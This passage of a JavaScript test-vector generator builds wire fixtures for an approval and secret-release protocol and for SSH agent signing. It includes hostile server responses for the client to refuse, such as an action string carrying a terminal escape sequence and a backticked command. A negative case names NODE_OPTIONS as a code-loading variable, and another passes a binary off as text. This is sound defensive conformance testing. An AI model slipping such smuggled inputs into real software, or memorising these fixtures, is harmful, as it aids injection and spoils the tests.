  const otherDeviceBinding = { ...main.binding, deviceId: k2.deviceId };
  files["wire/approvals.json"] = file(
    "approvals",
    "Create an approval for the main scenario (request-digest.json and display.json, git provider, two variables, passEnv empty).",
    await signed(BASE_PATH + "approvals", { binding: wireBinding(main.binding), requestDigest: main.requestDigest }),
    [
      resp("pending", 200, { status: "pending", approvalId: APPROVAL_ID, action: displayMain.action, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 }),
      resp("not_enrolled", 200, { status: "not_enrolled", enrolUrl: `https://${AUTHORITY}/enrol` }),
      resp("cooling_down", 200, { status: "cooling_down", retryAfterSeconds: 30 }),
      resp("rate_limited", 200, { status: "rate_limited", retryAfterSeconds: 60 }),
      resp("session_locked", 200, { status: "session_locked", retryAfterSeconds: 300 }),
      resp("refused: digest mismatch", 200, { status: "refused", code: "digest_mismatch" }),
      resp("refused: policy", 200, { status: "refused", code: "policy" }),
      resp("refused: invalid request", 200, { status: "refused", code: "invalid_request" }),
      resp(
        "pending with a different action containing ESC: shape-valid, so the client goes on but prints its own action",
        200,
        { status: "pending", approvalId: APPROVAL_ID, action: "Run \u001b[2K`true` safely", expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 },
        { exit: null, prints: `Waiting for approval ${await approvalRef(APPROVAL_ID)}: ${displayMain.action}`, rule: "§14.1 the waiting line uses the locally built action" },
      ),
      resp(
        "hostile: action of 161 units",
        200,
        { status: "pending", approvalId: APPROVAL_ID, action: "x".repeat(161), expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 },
        clientRefuses("§13.5 action is a string of at most 160 units"),
      ),
      resp(
        "hostile: approvalId outside the grammar",
        200,
        { status: "pending", approvalId: "apr_TEST_0001", action: displayMain.action, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/x`, notified: 1 },
        clientRefuses("§13.1 approvalId grammar"),
      ),
      resp("hostile: unknown status", 200, { status: "approved_by_magic" }, clientRefuses("§14.2 unknown value is an unexpected response")),
    ],
    [
      neg(
        "passEnv names a code-loading variable (NODE_OPTIONS)",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(policyBinding), requestDigest: await pp.requestDigestHex(policyBinding) }),
        "§13.5 passEnv policy",
        200,
        { status: "refused", code: "policy" },
      ),
      neg(
        "binding.deviceId is not the keyid",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(otherDeviceBinding), requestDigest: await pp.requestDigestHex(otherDeviceBinding) }),
        "§13.5 binding.deviceId == keyid",
        200,
        { status: "refused", code: "invalid_request" },
      ),
      neg(
        "requestDigest does not match the binding",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(main.binding), requestDigest: "0".repeat(64) }),
        "§13.5 recompute",
        200,
        { status: "refused", code: "digest_mismatch" },
      ),
    ],
  );
  files["wire/approvals-get.json"] = file(
    "approvals/get",
    "Long poll; waitMs at most 25000.",
    await signed(BASE_PATH + "approvals/get", { approvalId: APPROVAL_ID, waitMs: 25000 }),
    [
      resp("pending", 200, { status: "pending", expiresAt }),
      resp("approved", 200, { status: "approved" }),
      resp("denied", 200, { status: "denied" }),
      resp("expired", 200, { status: "expired" }),
      resp("failed", 200, { status: "failed" }),
      resp("cancelled", 200, { status: "cancelled" }),
      resp("not_found", 200, { status: "not_found" }),
      resp("pending with backoff", 200, { status: "pending", expiresAt, retryAfterSeconds: 5 }),
      resp("hostile: negative retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: -1 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
      resp("hostile: fractional retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: 1.5 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
      resp("hostile: zero retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: 0 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
    ],
    [
      neg("approvalId outside the grammar", await signed(BASE_PATH + "approvals/get", { approvalId: "apr_TEST_0001", waitMs: 25000 }), "§13.1 approvalId grammar", 400, { error: "invalid_request" }),
      neg(
        "another device's approval",
        await signed(BASE_PATH + "approvals/get", { approvalId: APPROVAL_ID, waitMs: 25000 }, k2),
        "§13.1 ownership",
        200,
        { status: "not_found" },
        `${APPROVAL_ID} was created by test-key-1`,
      ),
    ],
  );
  files["wire/approvals-cancel.json"] = file("approvals/cancel", "Best effort.", await signed(BASE_PATH + "approvals/cancel", { approvalId: APPROVAL_ID }), [
    resp("cancelled", 200, { status: "cancelled" }),
    resp("already decided", 200, { status: "approved" }),
    resp("not_found", 200, { status: "not_found" }),
  ]);
  const releaseBody = { approvalId: release.approvalId, requestDigest: main.requestDigest, recipientKey: b64url(rcpt.pk) };
  const approvedState = `${APPROVAL_ID} approved for test-key-1, grant not redeemed`;
  files["wire/release.json"] = file(
    "release",
    "Redeems the once grant and releases every mapped entry, all or nothing. The ok response is the main scenario of hpke-release.json, signed by the test server key of release-signature.json (serverSignature, §11.5).",
    await signed(BASE_PATH + "release", releaseBody),
    [
      resp("ok", 200, { ok: true, leaseSeconds: 600, values: release.values.map((v) => ({ name: v.mapping.name, enc: v.enc, ct: v.ct })), serverSignature: release.serverSignature }),
      resp("hostile: ok without serverSignature", 200, { ok: true, leaseSeconds: 600, values: release.values.map((v) => ({ name: v.mapping.name, enc: v.enc, ct: v.ct })) }, clientRefuses("§11.4 check 4 bad_server_signature")),
      ...["no_grant", "not_found", "entry_inactive", "too_short", "policy"].map((code) => resp(code, 200, { ok: false, code })),
      resp("unavailable (grant not redeemed; retry after retryAfterSeconds may succeed)", 200, { ok: false, code: "unavailable", retryAfterSeconds: 10 }),
    ],
    [
      neg("requestDigest differs from the approval's", await signed(BASE_PATH + "release", { ...releaseBody, requestDigest: "0".repeat(64) }), "§13.8", 200, { ok: false, code: "no_grant" }, approvedState),
      neg("recipientKey differs from the approval's", await signed(BASE_PATH + "release", { ...releaseBody, recipientKey: b64url(k2.publicKey) }), "§13.8", 200, { ok: false, code: "no_grant" }, approvedState),
      neg("approval not (yet) approved", await signed(BASE_PATH + "release", releaseBody), "§13.8", 200, { ok: false, code: "no_grant" }, `${APPROVAL_ID} pending`),
      neg("repeat after a lost response (grant already redeemed)", await signed(BASE_PATH + "release", releaseBody), "§13.8", 200, { ok: false, code: "no_grant" }, `${APPROVAL_ID} approved, grant redeemed`),
      neg("another device's approval", await signed(BASE_PATH + "release", releaseBody, k2), "§13.1 ownership", 200, { ok: false, code: "not_found" }, approvedState),
    ],
  );
  // ---- the two sign targets (PROTOCOL.md §13.10, §13.11)
  const direct = signing.scenarios.find((c) => c.name === "login, direct");
  const resign = async (sign, key = k1) => ({ sign, requestDigest: hex(await sha256(ssh.signRequestBytes(key.deviceId, sign))) });
  const lastForwarding = structuredClone(direct.sign);
  lastForwarding.login.binds[0].forwarding = true;
  const rsa = { ...structuredClone(direct.sign), algorithm: "rsa-sha2-256" };
  const signPending = { status: "pending", approvalId: APPROVAL_ID, action: `Sign an SSH login to ${direct.expect.destination} on build-box`, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 };
  files["wire/approvals-sign.json"] = file(
    "approvals/sign",
    "Create a signing approval for the direct login of sign-request.json (test-key-1). The server reads sign strictly (invalid_request; bad_data for a bind count outside 1..8), recomputes requestDigest with the keyid as deviceId (digest_mismatch), runs the checks (algorithm_not_allowed, bad_data), then applies policy. The pending action is the contract's buildSignDisplay action for device build-box.",
    await signed(BASE_PATH + "approvals/sign", { sign: direct.sign, requestDigest: direct.requestDigest }),
    [
      resp("pending", 200, signPending),
      resp("not_enrolled", 200, { status: "not_enrolled", enrolUrl: `https://${AUTHORITY}/enrol` }),
      resp("cooling_down", 200, { status: "cooling_down", retryAfterSeconds: 30 }),
      resp("rate_limited", 200, { status: "rate_limited", retryAfterSeconds: 60 }),
      resp("session_locked", 200, { status: "session_locked", retryAfterSeconds: 300 }),
      ...["invalid_request", "policy", "digest_mismatch", "bad_data", "algorithm_not_allowed"].map((code) => resp(`refused: ${code}`, 200, { status: "refused", code })),
      resp("hostile: refused with a sign route code (key_mismatch)", 200, { status: "refused", code: "key_mismatch" }, clientRefuses("§13.10 refusal codes")),
      resp("hostile: action of 161 units", 200, { ...signPending, action: "x".repeat(161) }, clientRefuses("§13.5 action is a string of at most 160 units")),
    ],
    [
      neg("requestDigest does not match the sign request", await signed(BASE_PATH + "approvals/sign", { sign: direct.sign, requestDigest: "0".repeat(64) }), "§13.10 recompute", 200, { status: "refused", code: "digest_mismatch" }),
      neg("signed by another device (requestDigest binds the keyid)", await signed(BASE_PATH + "approvals/sign", { sign: direct.sign, requestDigest: direct.requestDigest }, k2), "§13.10 recompute with the keyid", 200, { status: "refused", code: "digest_mismatch" }),
      neg("an unknown member in sign", await signed(BASE_PATH + "approvals/sign", { sign: { ...direct.sign, host: "example.invalid" }, requestDigest: direct.requestDigest }), "§6.4 strict reader", 200, { status: "refused", code: "invalid_request" }),
      neg("no binds (D5)", await signed(BASE_PATH + "approvals/sign", { sign: { ...direct.sign, login: { binds: [] } }, requestDigest: direct.requestDigest }), "§6.4 binds 1..8", 200, { status: "refused", code: "bad_data" }),
      neg("the last bind is marked forwarding", await signed(BASE_PATH + "approvals/sign", await resign(lastForwarding)), "§6.4 login checks", 200, { status: "refused", code: "bad_data" }),
      neg("an algorithm outside the contract list", await signed(BASE_PATH + "approvals/sign", await resign(rsa)), "§6.4 algorithm", 200, { status: "refused", code: "algorithm_not_allowed" }),
    ],
  );
  const user = signing.user;
  const sigBlob = await user.sign(fromB64url(direct.sign.data));
  const signBody = { approvalId: APPROVAL_ID, requestDigest: direct.requestDigest, sign: direct.sign };
  const signApproved = `${APPROVAL_ID} approved for test-key-1 (the direct login), grant not redeemed`;
  const otherSign = structuredClone(direct.sign);
  otherSign.entryRef = "other-key";
  files["wire/sign.json"] = file(
    "sign",
    "Signs with the vault entry's key under a once signing grant and returns only the SSH signature blob (string algorithm ‖ string signature). The ok response is the Ed25519 signature of the direct login's data by the user test key of sign-request.json (deterministic). pp checks only the blob's algorithm and length (plan SB24).",
    await signed(BASE_PATH + "sign", signBody),
    [
      resp("ok", 200, { ok: true, signature: b64url(sigBlob) }),
      resp("hostile: ok, the blob names another algorithm", 200, { ok: true, signature: b64url(concat(ssh.str("ssh-mldsa44-ed25519"), ssh.str(sigBlob.subarray(4 + 11 + 4)))) }, clientRefuses("§13.11 signature algorithm and length")),
      resp("hostile: ok, a 63-byte Ed25519 signature", 200, { ok: true, signature: b64url(concat(ssh.str("ssh-ed25519"), ssh.str(sigBlob.subarray(4 + 11 + 4, 4 + 11 + 4 + 63)))) }, clientRefuses("§13.11 signature algorithm and length")),
      ...["no_grant", "not_found", "entry_inactive", "too_short", "policy", "algorithm_not_allowed", "key_mismatch", "bad_data", "not_signing_key"].map((code) => resp(code, 200, { ok: false, code })),
      resp("unavailable (grant not redeemed; retry after retryAfterSeconds may succeed)", 200, { ok: false, code: "unavailable", retryAfterSeconds: 10 }),
    ],
    [
      neg("requestDigest differs from the approval's", await signed(BASE_PATH + "sign", { ...signBody, requestDigest: "0".repeat(64) }), "§13.11", 200, { ok: false, code: "no_grant" }, signApproved),
      neg("sign differs from the approved request (its own digest)", await signed(BASE_PATH + "sign", { approvalId: APPROVAL_ID, ...(await resign(otherSign)) }), "§13.11", 200, { ok: false, code: "no_grant" }, signApproved),
      neg("approval not (yet) approved", await signed(BASE_PATH + "sign", signBody), "§13.11", 200, { ok: false, code: "no_grant" }, `${APPROVAL_ID} pending`),
      neg("another device's approval", await signed(BASE_PATH + "sign", signBody, k2), "§13.1 ownership", 200, { ok: false, code: "not_found" }, signApproved),
    ],
  );

  // ---- revision 3: approvals with an intent and a review member (signed after every older file, so their nonces keep their values)
  {
    const b = v3.binding;
    const requestDigest = await pp.requestDigestHex(b);
    const body = { binding: wireBinding(b), requestDigest, review: v3.review };
    const display = await pp.displayVector(b, { name: "build-box", assurance: "software" });
    const pending = { status: "pending", approvalId: APPROVAL_ID, action: display.action, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 };
    const refused = { status: "refused", code: "invalid_request" };
    const reSign = async (binding, review) => {
      const d = await pp.requestDigestHex(binding);
      return signed(BASE_PATH + "approvals", { binding: wireBinding(binding), requestDigest: d, ...(review !== undefined ? { review } : {}) });
    };
    const { intent: _drop, ...noIntent } = b;
    const textFile = v3.review.files.findIndex((f) => f.content !== undefined);
    const withFile = (i, patch) => ({ ...v3.review, files: v3.review.files.map((f, j) => (j === i ? { ...f, ...patch } : f)) });
    const elf = concat(Uint8Array.of(0x7f, 0x45, 0x4c, 0x46), utf8(" stand-in\n"));
    // A modified client reports an ELF argument file as text and sends it: everything recomputes but the classification.
    const lying = await v3Scenario(keys, rcpt, (x) => ({ ...x, args: [{ ...x.args[0], content: elf, size: BigInt(elf.length), ckind: "text" }] }));
    const contentOf = (i) => fromB64url(v3.review.files[i].content);
    const altered = contentOf(textFile).slice();
    altered[altered.length - 2] ^= 0x01;
    files["wire/approvals-v3.json"] = file(
      "approvals",
      "Protocol revision 3: create an approval with the stated intent (binding.intent, after context) and the review member, for request-digest.json's case \"git and script providers, with intent\" (bash deploy.sh staging, one followed import, one unresolved source, one remote fetch; script-digest-v2.json's case \"the revision 3 wire scenario\"). The body is { binding, requestDigest, review } in that order; bodyText is the exact text. review.files repeats the script provider's version 2 records (path and real base64url of the raw bytes, role, size as a decimal string, x, kind, binding, sha256 when bound by content, content as base64url for text files bound by content while the running total of decoded content stays at most 1048576 bytes); the server rebuilds the script entry's digestInput from them, checks every content against its sha256 and size and classifies it, and requires the program record to be binding.program and every argument record to be an argv path. The Display and action are those of the same binding without intent.",
      await signed(BASE_PATH + "approvals", body),
      [resp("pending", 200, pending)],
      [
        neg("review without binding.intent", await reSign(noIntent, v3.review), "§13.5 review and intent together", 200, refused),
        neg("binding.intent without review", await reSign(b, undefined), "§13.5 review and intent together", 200, refused),
        neg("a content that does not hash to its sha256", await reSign(b, withFile(textFile, { content: b64url(altered) })), "§13.5 review content", 200, refused),
        neg("a record changed (role), so digestInput does not recompute", await reSign(b, withFile(textFile, { role: "import" })), "§13.5 review recompute", 200, refused),
        neg("a text record whose content classifies as binary (a modified client; the binding and digestInput agree with it)", await reSign(lying.binding, lying.review), "§13.5 review classification", 200, refused),
      ],
    );
    const f = files["wire/approvals-v3.json"];
    let parsed = null;
    try {
      parsed = JSON.parse(f.request.bodyText);
    } catch {}
    check("wire approvals-v3: the body parses, members binding, requestDigest, review in that order", parsed !== null && JSON.stringify(Object.keys(parsed)) === JSON.stringify(["binding", "requestDigest", "review"]));
    check("wire approvals-v3: the binding has intent", parsed?.binding?.intent === V3_INTENT);
    const wb3 = parsed ? bindingFromWire(parsed.binding) : null;
    check("wire approvals-v3: requestDigest recomputes from the binding", wb3 !== null && (await pp.requestDigestHex(wb3)) === parsed.requestDigest);
    const script = wb3?.context.find((c) => c.name === "script");
    let recomputed = null;
    try {
      recomputed = await v2.readReview(parsed.review, { cwd: wb3.cwd, program: wb3.program, argv: wb3.argv });
    } catch {}
    check("wire approvals-v3: review recomputes to the binding's script digestInput", recomputed !== null && script !== undefined && hex(recomputed.digestInput) === hex(script.digestInput));
    let contentOk = true;
    for (const r of parsed?.review?.files ?? []) {
      if (r.content === undefined) continue;
      const c = fromB64url(r.content);
      contentOk &&= hex(await sha256(c)) === r.sha256 && String(c.length) === r.size && r.kind === "text" && v2.classifyContent(c) === "text";
    }
    check("wire approvals-v3: every content hashes to its sha256, has its size and is text", contentOk && (parsed?.review?.files ?? []).some((r) => r.content !== undefined));
    check("wire approvals-v3: the review has a binary program without content, an argument and an import with content, an unresolved and a remote entry",
      parsed !== null &&
      JSON.stringify(parsed.review.files.map((r) => [r.role, r.kind, r.content !== undefined])) === JSON.stringify([["program", "binary", false], ["argument", "text", true], ["import", "text", true]]) &&
      parsed.review.unresolved.length === 1 && parsed.review.remote.length === 1 && parsed.review.inline.length === 0);
    const { intent: _x, ...bare } = b;
    const displayBare = await pp.displayVector(bare, { name: "build-box", assurance: "software" });
    check("wire approvals-v3: the intent is not in the Display (same displayDigest without it)", displayBare.displayDigest === display.displayDigest);
    for (const n of f.negativeRequests) {
      const body = n.request.body;
      let refusedByReader = false;
      try {
        if (body.review === undefined || body.binding.intent === undefined) refusedByReader = true;
        else {
          const wbn = bindingFromWire(body.binding);
          const r = await v2.readReview(body.review, { cwd: wbn.cwd, program: wbn.program, argv: wbn.argv });
          refusedByReader = hex(r.digestInput) !== hex(wbn.context.find((c) => c.name === "script").digestInput);
        }
      } catch {
        refusedByReader = true;
      }
      check(`wire approvals-v3 negative "${n.name}": refused, while its requestDigest recomputes`, refusedByReader && (await pp.requestDigestHex(bindingFromWire(body.binding))) === body.requestDigest);
    }
  }

  const dupBody = `{"approvalId":"${APPROVAL_ID}","approvalId":"${APPROVAL_ID_2}","waitMs":25000}`;
  files["wire/errors.json"] = {
    ...header("PROTOCOL.md §13.9", "HTTP-level errors, the same on every path; then request targets and bodies refused before any other work."),
    responses: [
      resp("malformed JSON, schema violation or duplicate JSON member", 400, { error: "invalid_request" }),
      resp("query string present", 400, { error: "invalid_request" }),
      resp("unknown device", 401, { error: "unauthorized", reason: "unknown_device" }),
      resp("created outside the window", 401, { error: "unauthorized", reason: "stale" }),
      resp("any other verification failure", 401, { error: "unauthorized", reason: "invalid_signature" }),
      resp("revoked device", 403, { error: "revoked" }),
      resp("unknown path (any target other than the nine of §13, byte for byte)", 404, { error: "not_found" }),
      resp("not POST", 405, { error: "method_not_allowed" }),
      resp("body over 64 KiB, or over 1.75 MiB on approvals/sign and sign (reading stops at one more byte whatever Content-Length says)", 413, { error: "too_large" }),
      resp("server-side rate limit before verification", 429, { error: "rate_limited", retryAfterSeconds: 30 }),
      resp("transient", 503, { error: "unavailable", retryAfterSeconds: 10 }),
    ],
    targets: [
      ...["hello", "enrol", "enrol/status", "approvals", "approvals/get", "approvals/cancel", "release", "approvals/sign", "sign"].map((t) => ({ target: BASE_PATH + t, accepted: true })),
      { target: "/device/v1//approvals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/%61pprovals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/approvals/", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/Approvals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
    ],
    bodies: [{ name: "duplicate JSON member", path: BASE_PATH + "approvals/get", bodyText: dupBody, server: { httpStatus: 400, body: { error: "invalid_request" } } }],
  };
  // Cross-checks between wire, digest and display vectors.
  const wb = bindingFromWire(files["wire/approvals.json"].request.body.binding);
  check("wire approvals: requestDigest recomputes from the binding", (await pp.requestDigestHex(wb)) === main.requestDigest);
  check("wire approvals: body carries passEnv", Array.isArray(files["wire/approvals.json"].request.body.binding.passEnv));
  check("wire approvals: binding deviceId equals keyid", files["wire/approvals.json"].request.headers["signature-input"].includes(`keyid="${wb.deviceId}"`));
  check("wire enrol: keyid equals deviceId(publicKey)", files["wire/enrol.json"].request.headers["signature-input"].includes(`keyid="${await pp.deviceId(fromB64url(enrolBody.publicKey))}"`));
  check("wire enrol: the negative case's keyid differs from deviceId(publicKey)", !files["wire/enrol.json"].negativeRequests[0].request.headers["signature-input"].includes(`keyid="${k3.deviceId}"`));
  check("wire: NODE_OPTIONS is code-loading", pp.isCodeLoading("NODE_OPTIONS"));
  const USER_CODE_RE = /^[ABCDEFGHJKMNPQRSTVWXYZ23456789]{8}$/;
  for (const r of files["wire/enrol.json"].responses) {
    if (r.body.userCode !== undefined) check(`wire enrol "${r.name}": userCode grammar matches client verdict`, USER_CODE_RE.test(r.body.userCode) === !(r.client && r.client.rule.includes("userCode")));
  }
  // §13.3, §13.6, §14.1: pollAfterSeconds and retryAfterSeconds in a 200 body are integers ≥ 1 (then capped at 60).
  for (const f of Object.values(files)) {
    for (const r of f.responses ?? []) {
      for (const m of ["pollAfterSeconds", "retryAfterSeconds"]) {
        if (r.httpStatus !== 200 || r.body?.[m] === undefined) continue;
        const ok = Number.isInteger(r.body[m]) && r.body[m] >= 1;
        check(`wire "${r.name}": ${m} bound matches client verdict`, ok === !(r.client && r.client.exit === 71 && r.client.rule.includes(m)));
      }
    }
  }
  for (const f of Object.values(files)) {
    for (const r of f.responses ?? []) if (r.body?.approvalId !== undefined) check(`wire "${r.name}": approvalId grammar matches client verdict`, APPROVAL_ID_RE.test(r.body.approvalId) === !(r.client && r.client.exit === 71 && r.client.rule.includes("approvalId")));
  }
  check("wire: APPROVAL_ID matches the grammar", APPROVAL_ID_RE.test(APPROVAL_ID) && APPROVAL_ID_RE.test(APPROVAL_ID_2));
  check("wire approvals/sign: requestDigest recomputes with the keyid", hex(await sha256(ssh.signRequestBytes(k1.deviceId, files["wire/approvals-sign.json"].request.body.sign))) === files["wire/approvals-sign.json"].request.body.requestDigest);
  check("wire sign: the ok signature verifies over the data", await user.verifyRaw(fromB64url(direct.sign.data), sigBlob.subarray(4 + 11 + 4)));
  return files;
}

// ---------------------------------------------------------------- sign-request.json and ssh-agent.json (PROTOCOL.md §6.4)

// OpenSSH's own composite public key (packages/contract/test/vectors/openssh, BSD, see NOTICE there):
// only its public half is used, as the key of the hybrid login vector.
const HYBRID_PUB_LINE = readFileSync(join(HERE, "../../../../packages/contract/test/vectors/openssh/mldsa44-ed25519.pub"), "utf8").trim();
const HYBRID_BLOB = fromB64(HYBRID_PUB_LINE.split(" ")[1]);

async function sshKeys() {
  const user = await ssh.ed25519FromSeed(await labelBytes("papers-please pp TEST SSH USER KEY 1 - never use"));
  const hosts = [];
  for (let i = 1; i <= 3; i++) hosts.push(await ssh.ed25519FromSeed(await labelBytes(`papers-please pp TEST SSH HOST KEY ${i} - never use`)));
  const sids = [];
  for (let i = 1; i <= 3; i++) sids.push(await labelBytes(`papers-please pp TEST SSH session id ${i}`));
  return { user, hosts, sids };
}

const GIT_COMMIT_MESSAGE =
  "tree 4b825dc642cb6eb9a060e54bf8d69288fbee4904\n" +
  "parent 8d1f3c2b7a6e5d4c3b2a19087f6e5d4c3b2a1908\n" +
  "author Ada Example <ada@example.invalid> 1765900000 +1100\n" +
  "committer Ada Example <ada@example.invalid> 1765900000 +1100\n" +
  "\n" +
  "Fix the parser\n";

async function bindOf(host, sessionId, forwarding) {
  const signature = await host.sign(sessionId);
  check("ssh: host signature verifies", await host.verifyRaw(sessionId, signature.subarray(4 + 11 + 4)));
  return { hostKey: b64url(host.blob), sessionId: b64url(sessionId), signature: b64url(signature), forwarding };
}

async function signScenarios(deviceId) {
  const { user, hosts, sids } = await sshKeys();
  const scenarios = [];
  const login = async (name, { entryVersion, publicKey = user.blob, algorithm = "ssh-ed25519", path, user: who }) => {
    const binds = [];
    for (let i = 0; i < path.length; i++) binds.push(await bindOf(hosts[path[i]], sids[i], i < path.length - 1));
    const last = hosts[path[path.length - 1]];
    const method = path.length > 1 ? "publickey-hostbound-v00@openssh.com" : "publickey";
    const data = ssh.userauth({ sessionId: sids[path.length - 1], user: who, method, algorithm, keyBlob: publicKey, hostKey: last.blob });
    const sign = { entryRef: "ssh-key", ...(entryVersion ? { entryVersion } : {}), publicKey: b64url(publicKey), algorithm, purpose: "login", data: b64url(data), login: { binds } };
    const expect = {
      keyFingerprint: await ssh.fingerprint(publicKey),
      user: who,
      destination: await ssh.fingerprint(last.blob),
      hops: await Promise.all(path.slice(0, -1).map((h) => ssh.fingerprint(hosts[h].blob))),
      forwarded: path.length > 1,
    };
    scenarios.push({ name, sign, expect });
  };
  await login("login, direct", { path: [0], user: "git" });
  await login("login, forwarded through two hops", { path: [0, 1, 2], user: "deploy", entryVersion: "v2" });
  await login("login, direct, hybrid key", { path: [1], user: "git", publicKey: HYBRID_BLOB, algorithm: "ssh-mldsa44-ed25519" });
  const sshsig = async (name, { namespace, hashAlgorithm, message, repo }) => {
    const data = await ssh.sshsigSignedData(namespace, hashAlgorithm, message);
    const sign = { entryRef: "ssh-key", publicKey: b64url(user.blob), algorithm: "ssh-ed25519", purpose: "sshsig", data: b64url(data), sshsig: { message: b64url(message), ...(repo ? { repo } : {}) } };
    scenarios.push({ name, sign, expect: { keyFingerprint: await ssh.fingerprint(user.blob), namespace, hashAlgorithm, messageDigest: hex(await sha256(message)) } });
  };
  await sshsig("git commit with repo", {
    namespace: "git",
    hashAlgorithm: "sha512",
    message: utf8(GIT_COMMIT_MESSAGE),
    repo: { root: "/home/ada/src/papers-please", origin: "git@example.invalid:papers-please.git" },
  });
  await sshsig("sshsig without repo", { namespace: "file", hashAlgorithm: "sha256", message: utf8("papers-please test message\n") });
  // hash-only (SB28a): the agent socket's SSHSIG, no message and no repo; a forwarded one carries the connection's binds,
  // every one forwarding. The expected hash is computed here from the message the request leaves out.
  const hashOnly = async (name, { namespace, hashAlgorithm, message, path = [] }) => {
    const data = await ssh.sshsigSignedData(namespace, hashAlgorithm, message);
    const binds = [];
    for (let i = 0; i < path.length; i++) binds.push(await bindOf(hosts[path[i]], sids[i], true));
    const sign = { entryRef: "ssh-key", publicKey: b64url(user.blob), algorithm: "ssh-ed25519", purpose: "sshsig", data: b64url(data), sshsig: binds.length > 0 ? { binds } : {} };
    const hash = hex(new Uint8Array(await crypto.subtle.digest(hashAlgorithm === "sha256" ? "SHA-256" : "SHA-512", message)));
    check("ssh: hash-only data carries the message's hash", hex(data).endsWith(hash));
    const hops = await Promise.all(path.map((h) => ssh.fingerprint(hosts[h].blob)));
    scenarios.push({ name, sign, expect: { keyFingerprint: await ssh.fingerprint(user.blob), hashOnly: true, namespace, hashAlgorithm, hash, hops, forwarded: path.length > 0, forwardedFact: path.length > 0 ? `yes, through ${path.length} hops` : "no session bind (local, or forwarded by a client that does not bind)" } });
  };
  await hashOnly("sshsig hash-only, direct", { namespace: "file", hashAlgorithm: "sha512", message: utf8("papers-please test message\n") });
  await hashOnly("sshsig hash-only, forwarded through two hops", { namespace: "git", hashAlgorithm: "sha512", message: utf8(GIT_COMMIT_MESSAGE), path: [0, 1] });
  for (const sc of scenarios) {
    const bytes = ssh.signRequestBytes(deviceId, sc.sign);
    sc.canonicalHex = hex(bytes);
    sc.requestDigest = hex(await sha256(bytes));
  }
  return { scenarios, user, hosts, sids };
}

async function signRequestFile(deviceId, s) {
  return header("PROTOCOL.md §6.4", "The sign request of approvals/sign and sign (plan SB7-SB11, SB28a): each case is a valid request (the hash-only sshsig cases carry no message, and their expect.hash is the full hash the SSHSIG blob carries) read by the strict reader, its canonical bytes and requestDigest for deviceId, and the facts the checks derive. Keys: Ed25519 from fixed seeds (never use), and OpenSSH's published composite test key (public half only).", {
    deviceId,
    cases: s.scenarios.map((c) => ({ name: c.name, sign: c.sign, canonicalHex: c.canonicalHex, requestDigest: c.requestDigest, expect: c.expect })),
  });
}

async function sshAgentFile(s) {
  const { user, hosts, sids, scenarios } = s;
  const direct = scenarios.find((c) => c.name === "login, direct");
  const fwd = scenarios.find((c) => c.name === "login, forwarded through two hops");
  const nonGit = scenarios.find((c) => c.name === "sshsig without repo");
  const directData = fromB64url(direct.sign.data);
  const signature = await user.sign(directData);
  check("ssh-agent: the sign response verifies", await user.verifyRaw(directData, signature.subarray(4 + 11 + 4)));
  const m = (name, direction, bytes, fields) => ({ name, direction, hex: hex(bytes), fields });
  const bindFields = (b) => ({ hostKey: b.hostKey, sessionId: b.sessionId, signature: b.signature, forwarding: b.forwarding });
  const bindMsg = (b) => ssh.sessionBindMessage({ hostKey: fromB64url(b.hostKey), sessionId: fromB64url(b.sessionId), signature: fromB64url(b.signature), forwarding: b.forwarding });
  const messages = [
    m("request identities", "client to agent", ssh.frame(ssh.AGENT.REQUEST_IDENTITIES), {}),
    m("identities answer: the Ed25519 key and the hybrid key", "agent to client", ssh.frame(ssh.AGENT.IDENTITIES_ANSWER, u32(2), ssh.str(user.blob), ssh.str("ssh-key"), ssh.str(HYBRID_BLOB), ssh.str("hybrid-key")), {
      keys: [
        { publicKey: b64url(user.blob), comment: "ssh-key" },
        { publicKey: b64url(HYBRID_BLOB), comment: "hybrid-key" },
      ],
    }),
    m("session-bind, direct (not forwarding)", "client to agent", bindMsg(direct.sign.login.binds[0]), bindFields(direct.sign.login.binds[0])),
    m("session-bind, a forwarding hop", "client to agent", bindMsg(fwd.sign.login.binds[0]), bindFields(fwd.sign.login.binds[0])),
    m("sign request, login (data is the userauth request)", "client to agent", ssh.frame(ssh.AGENT.SIGN_REQUEST, ssh.str(user.blob), ssh.str(directData), u32(0)), { publicKey: b64url(user.blob), data: direct.sign.data, flags: 0 }),
    m("sign response", "agent to client", ssh.frame(ssh.AGENT.SIGN_RESPONSE, ssh.str(signature)), { signature: b64url(signature) }),
    m("sign request, SSHSIG (data is the signed-data blob)", "client to agent", ssh.frame(ssh.AGENT.SIGN_REQUEST, ssh.str(user.blob), ssh.str(fromB64url(nonGit.sign.data)), u32(0)), { publicKey: b64url(user.blob), data: nonGit.sign.data, flags: 0 }),
    m("success", "agent to client", ssh.frame(ssh.AGENT.SUCCESS), {}),
    m("failure", "agent to client", ssh.frame(ssh.AGENT.FAILURE), {}),
  ];
  const hostbound = fromB64url(fwd.sign.data);
  return header("draft-miller-ssh-agent; OpenSSH PROTOCOL.agent, PROTOCOL.sshsig", "Agent messages (each framed: uint32 length ‖ byte type ‖ contents) and the data a sign request carries, built from the keys and sessions of sign-request.json. The sign response is the Ed25519 signature of the direct login's data by the user test key (deterministic).", {
    keys: [
